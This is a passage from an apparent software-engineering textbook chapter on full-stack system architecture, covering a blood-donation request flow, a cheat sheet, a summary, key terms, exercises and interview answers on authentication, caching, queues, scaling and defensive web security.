9. **Queue.** The service adds a `notify-donors` job with `jobId: notify-<requestId>` to BullMQ (section 9.9) and invalidates the cached "open requests in Gujrat" key (section 9.10).
10. **Response.** The API returns `201 Created` with the new request in about 80 ms. The log line records the request ID, user ID, status and duration, without any personal data (section 9.12).
11. **Worker.** A worker takes the job, runs the PostGIS radius query for eligible O− donors within 10 km whose last donation was more than 90 days ago, and sends FCM pushes, recording each one so a retry never notifies twice (section 9.9).
12. **Donors.** Phones show the notification. A donor taps "I can help"; the Flutter app calls the API with her access token from secure storage, the Dio interceptor refreshes it if it expired (section 9.6), and the ownership and eligibility checks run again on the server.
13. **Live update.** The API emits a Socket.IO event to the hospital's room; the dashboard shows "1 donor on the way" without a page refresh (Chapter 25).
14. **Observability.** If the FCM provider is slow, the queue's waiting count rises on the dashboard and an alert fires; the retries with backoff deliver the notifications when FCM recovers (sections 9.12 and 9.14).
15. **Recovery.** That night, the database backup runs; each month, the team restores one into a scratch database to prove it works (section 9.14).

> **Key idea:** No single part of this flow is complicated. The skill of a full-stack engineer is knowing which part is responsible for which job, and making sure each one does its job even when the others fail.

## Architecture cheat sheet

| Problem | Building block or pattern |
|---|---|
| Never trust the client | Validate and authorise everything on the server |
| Code is tangled | Layers: controller → service → repository; NestJS modules |
| Many teams, independent deploys | Microservices (only then) |
| Store passwords | Argon2id or bcrypt, never plain or fast hashes |
| Stay logged in | Short access token + rotating refresh token, or session cookie |
| User edits someone else's record | Ownership check per record (IDOR) |
| Different settings per environment | Environment variables, validated at start-up |
| Secret keys | Server-side only, secret manager, least privilege |
| Large files | Object storage (S3) + pre-signed URLs |
| Slow or unreliable work | Queue + workers (BullMQ), idempotent jobs |
| Repeated expensive reads | Cache-aside with Redis and TTLs |
| Abuse, brute force, cost | Rate limiting, `429` + `Retry-After` |
| "What is going on?" | Structured logs, metrics, traces, request IDs |
| More traffic | Stateless instances behind a load balancer |
| Slow database | Indexes, pooling, cache, bigger machine, read replicas |
| Things fail | Health checks, timeouts, retries with backoff, circuit breakers |
| Data loss | Backups (3-2-1) and regular restore tests |

## Chapter summary

- In **client–server** architecture, clients display and collect input while servers enforce rules and store data. The server must **never trust the client**: validate and authorise everything on the server.
- A modern system adds building blocks only when needed: **CDN**, **load balancer**, **cache**, **object storage**, **queues and workers**, **real-time server**, **third-party services** and **observability**.
- A **monolith** is one deployable app; **microservices** are many. A **modular monolith** (NestJS modules) is the best default for small teams.
- **Layered architecture** separates controllers (HTTP), services (business rules) and repositories (database). **DTOs** describe API data; **entities** describe stored data.
- A request passes through DNS, TLS, the load balancer, middleware, guards, pipes, the three layers, the cache and the database. Each step has its own typical failure and status code.
- **Authentication** proves identity; **authorisation** decides permissions. Hash passwords with **Argon2id** or **bcrypt** (slow and salted). Use short **access tokens** and rotating **refresh tokens**. Combine **RBAC** with per-record **ownership checks** to prevent **IDOR**.
- Configuration lives in **environment variables**, validated at start-up. **Secrets** stay on servers, differ per environment and follow least privilege.
- Files go to **object storage**; the database stores keys; clients upload with **pre-signed URLs**.
- **Queues** move slow work to **workers** with retries; jobs must be **idempotent**.
- **Cache-aside** with Redis and TTLs speeds up reads; invalidation and stampedes are the hard parts.
- **Rate limiting** (token bucket, sliding window) protects accounts, servers and money.
- **Logs, metrics and traces**, joined by **request IDs**, make the system observable. Measure latency in **percentiles**.
- Scale **horizontally** with **stateless** servers behind a **load balancer**; fix queries, pool connections and cache before scaling the database.
- **Reliability** comes from health checks (liveness vs readiness), timeouts, retries with backoff and jitter, idempotency keys, circuit breakers, graceful shutdown and tested backups.
- Security fundamentals: **HTTPS** and HSTS everywhere, validation at the boundary, parameterised queries, escaped output, protection against **XSS**, **CSRF**, **IDOR** and **SSRF**, guided by the **OWASP Top 10:2025**.
- **System design** follows a method: requirements, estimates, API, data model, high-level design, deep dives, bottlenecks and trade-offs.

## Key terms

| Term | Simple meaning |
|---|---|
| Client–server | Clients ask; servers answer and enforce rules |
| Trust boundary | The line between devices you do not control and servers you do |
| Monolith | One application deployed as a single unit |
| Microservices | Many small services, each deployed separately, talking over the network |
| Modular monolith | One deployable app with strict internal module boundaries |
| Layered architecture | Controllers, services and repositories, each calling only the next |
| DTO | The shape of data crossing the API boundary |
| Authentication / authorisation | Proving who you are / deciding what you may do |
| Salt | A random value mixed into each password hash |
| Argon2id / bcrypt | Slow, salted password-hashing algorithms |
| Access / refresh token | Short-lived token for requests / long-lived token to get new ones |
| Token rotation | Issuing a new refresh token on every refresh and revoking the old one |
| RBAC | Permissions granted by role |
| IDOR | Accessing another user's record by changing an ID |
| Environment | A place the app runs: local, test, staging, production |
| Secret manager | A service that stores and delivers secrets securely |
| Object storage / bucket | File storage service (S3) / a named container in it |
| Pre-signed URL | A temporary URL that allows one specific upload or download |
| Queue / worker | A list of pending jobs / a process that runs them |
| Idempotent | Running it twice has the same effect as running it once |
| Cache-aside | Check the cache, load on a miss, store with a TTL |
| TTL | How long a cached value lives before it expires |
| Cache stampede | Many requests rebuilding the same expired cache key at once |
| Rate limiting | Capping requests per client per time period |
| Token bucket | Rate-limit algorithm allowing bursts and a steady average |
| Observability | Understanding a running system from logs, metrics and traces |
| p95 / p99 | The latency under which 95% / 99% of requests finish |
| Vertical / horizontal scaling | A bigger machine / more machines |
| Stateless server | A server that keeps no important data between requests |
| Load balancer | Spreads incoming requests across healthy instances |
| Read replica | A read-only copy of the database |
| SLI / SLO / SLA | A measurement / a target / a contract |
| Liveness / readiness | "Is it alive?" / "Can it serve traffic now?" |
| Exponential backoff with jitter | Waiting longer, with randomness, between retries |
| Circuit breaker | Stops calling a failing service for a while |
| RPO / RTO | How much data you may lose / how long recovery may take |
| OWASP Top 10 | The standard list of the most critical web app security risks |
| SQL injection | Untrusted input executed as part of a SQL query |
| XSS | Attacker's script running in your page in a victim's browser |
| CSRF | Another site making a victim's browser send requests to yours |
| SSRF | Tricking your server into fetching internal URLs |

## Exercises

1. Draw the system diagram for Pillpoint (Next.js + NestJS + PostgreSQL + Google Maps). Mark the trust boundary, and list which building blocks from section 9.2 it needs on day one and which it can add later.
2. For each of these, say whether it belongs in a controller, a service or a repository: reading a query parameter, the 90-day cooldown rule, a Prisma `findMany`, choosing the HTTP status code, sending a job to a queue.
3. Write a Zod schema that validates `PORT`, `DATABASE_URL`, `OPENAI_API_KEY` (must start with `sk-`) and `LOG_LEVEL` (one of `debug`, `info`, `warn`, `error`, default `info`). Run it with and without the variables set.
4. Run `password.ts` from section 9.6. Hash the same password three times and explain why the results differ. Then measure how long one hash takes with `console.time`.
5. Run `jwt.ts`. Decode the token's payload with `Buffer.from(part, "base64url").toString()` and read the claims. Then change one character of the signature and show that verification fails.
6. Explain, with a sequence diagram in a `text` block, what happens when a Flutter app's access token expires in the middle of a session, including refresh token rotation.
7. Write a NestJS service method `cancelRequest(requestId, user)` that prevents IDOR: staff may cancel only their own hospital's open requests, admins may cancel any.
8. Extend `TokenBucket` with a method `retryAfterSeconds()` that returns how long the client must wait for the next token, so you can set the `Retry-After` header.
9. Write the job options and the database constraint that make a "send donation reminder" job safe to retry. Explain what happens if the worker crashes after sending the SMS but before marking it sent.
10. BloodBridge's "open requests in my city" endpoint is slow. Design a caching strategy: the key format, the TTL, and exactly when the key is invalidated.
11. Estimate the load for ScamShield AI with 50,000 daily users who each scan 3 messages a day, where each scan calls OpenAI and takes 2 seconds. How many scans per second at peak? How many OpenAI calls are in progress at the same moment? What would you rate-limit?
12. Find and fix the security problems in this endpoint: `GET /donors/search?city=...` builds SQL with a template string, returns full donor rows including phone numbers to any logged-in user, and has no rate limit.
13. Do a full system design (all eight steps of section 9.16) for Pillpoint: patients search medicines by name and see pharmacies that have them in stock within 5 km, and pharmacies update stock from their own dashboard.
14. For your design in exercise 13, write a table of five failures (as in section 9.17, step 7) with their effects and mitigations.

## Interview questions

> **Interview:** What is the difference between authentication and authorisation?

Authentication establishes who the user is, for example by verifying a password hash or a token signature. Authorisation decides whether that authenticated user may perform a specific action on a specific resource, for example through roles combined with ownership checks. Authentication comes first; a failure is a 401. An authorisation failure for a known user is a 403. Both must be enforced on the server on every request, because the client can be modified.

> **Interview:** How should passwords be stored?

Never in plain text and never with a fast hash such as MD5 or SHA-256. Use a slow, salted, purpose-built algorithm: Argon2id is the current first choice, with bcrypt (cost 12 or more) or scrypt also acceptable. A unique random salt per password defeats precomputed tables and stops identical passwords from having identical hashes; the work factor makes each guess expensive. The library stores the salt and parameters in the hash string, and verification uses a constant-time comparison. Add rate limiting on login to slow online guessing.

> **Interview:** Why use both access tokens and refresh tokens?

A short-lived access token, typically 5 to 15 minutes, is sent with every request and verified without a database lookup, so it is fast and stateless, and if it is stolen it soon expires. A long-lived refresh token is sent only to the refresh endpoint and is stored, hashed, on the server, so it can be revoked. Rotating the refresh token on every use and detecting reuse of an old one lets the server discover theft and revoke the whole login. Together they give both performance and control.

> **Interview:** Monolith or microservices for a new product?

For a new product and a small team, a well-structured modular monolith. It is simpler to develop, test, deploy and debug, function calls are fast and reliable, and transactions are easy. Microservices solve team-scaling and independent-deployment problems but add network failures, distributed data consistency, tracing and operational overhead. I would keep strict module boundaries so a module can be extracted into a service later if a real need appears, such as very different scaling requirements or a separate team.

> **Interview:** How would you make an API scale horizontally?

Make the API servers stateless: sessions in Redis or stateless tokens, files in object storage, caches and rate-limit counters in Redis, scheduled jobs in a single scheduler or a queue. Then run several identical instances behind a load balancer with health checks, and add instances as load grows. For WebSockets, configure sticky sessions and a shared adapter such as the Socket.IO Redis adapter. The database usually becomes the limit next, so optimise queries and indexes, use connection pooling and caching, then scale vertically and add read replicas.

> **Interview:** What is the difference between a liveness check and a readiness check?

A liveness check tells the platform whether the process is alive; if it fails, the instance is restarted. It should be trivial and must not depend on external services, or a database outage would cause a restart loop. A readiness check tells the load balancer whether the instance can serve traffic now, typically by checking database and cache connectivity; if it fails, traffic is routed elsewhere until it passes again, but the instance is not restarted.

> **Interview:** How do you prevent SQL injection?

Never build SQL by concatenating or interpolating user input. Use parameterised queries, where the SQL text and the values are sent separately, so values can only ever be treated as data: `$1` placeholders with `pg`, Prisma's normal methods or its `$queryRaw` tagged template, and `%s` parameters in Python drivers. Add input validation at the boundary and a database user with least privilege to limit the damage of any mistake.

> **Interview:** What is IDOR and how do you prevent it?

Insecure direct object reference is when an endpoint accepts an identifier, such as `/requests/8812`, and returns or modifies that record without checking that the current user is allowed to access it, so an attacker simply changes the ID. It is part of Broken Access Control, the top OWASP risk. Prevention is an authorisation check on every record access, ideally by including the owner in the query itself (`where id = ? and hospital_id = ?`), plus deny-by-default rules and tests that try to access other users' data. Random UUIDs make guessing harder but are not a fix on their own.

> **Interview:** When would you use a message queue?

When work is slow, unreliable or large and the user does not need the final result in the same response: sending notifications, emails and SMS, processing images, generating reports, calling external APIs such as OpenAI for long tasks. The API adds a job and responds immediately, and workers process jobs with retries and backoff. Queues also smooth traffic spikes and isolate failures in third-party services. Jobs must be idempotent because they can run more than once, and failed jobs must be monitored.

> **Interview:** Walk me through how you would design a live location tracking system.

I would start with requirements and numbers: for example 20,000 devices every 10 seconds is about 2,000 writes per second and around 17 GB of history per day, so ingestion is the hard part. Devices keep a WebSocket connection to stateless gateway instances behind a load balancer with sticky sessions and a Redis adapter. The gateway validates each point, stores the latest position in Redis, broadcasts it to the organisation's room, and queues it; workers batch-insert history into PostgreSQL partitioned by day, which also makes 30-day retention a simple partition drop. Alerts such as geofence exits are evaluated by workers with PostGIS and deduplicated. Remote commands are stored in the database with a status, delivered over the socket or by FCM when offline, acknowledged by the device and applied idempotently. I would finish with failure cases, such as a gateway crash or reconnect storms, and the trade-offs, such as eventual consistency for history in exchange for cheap high write rates.
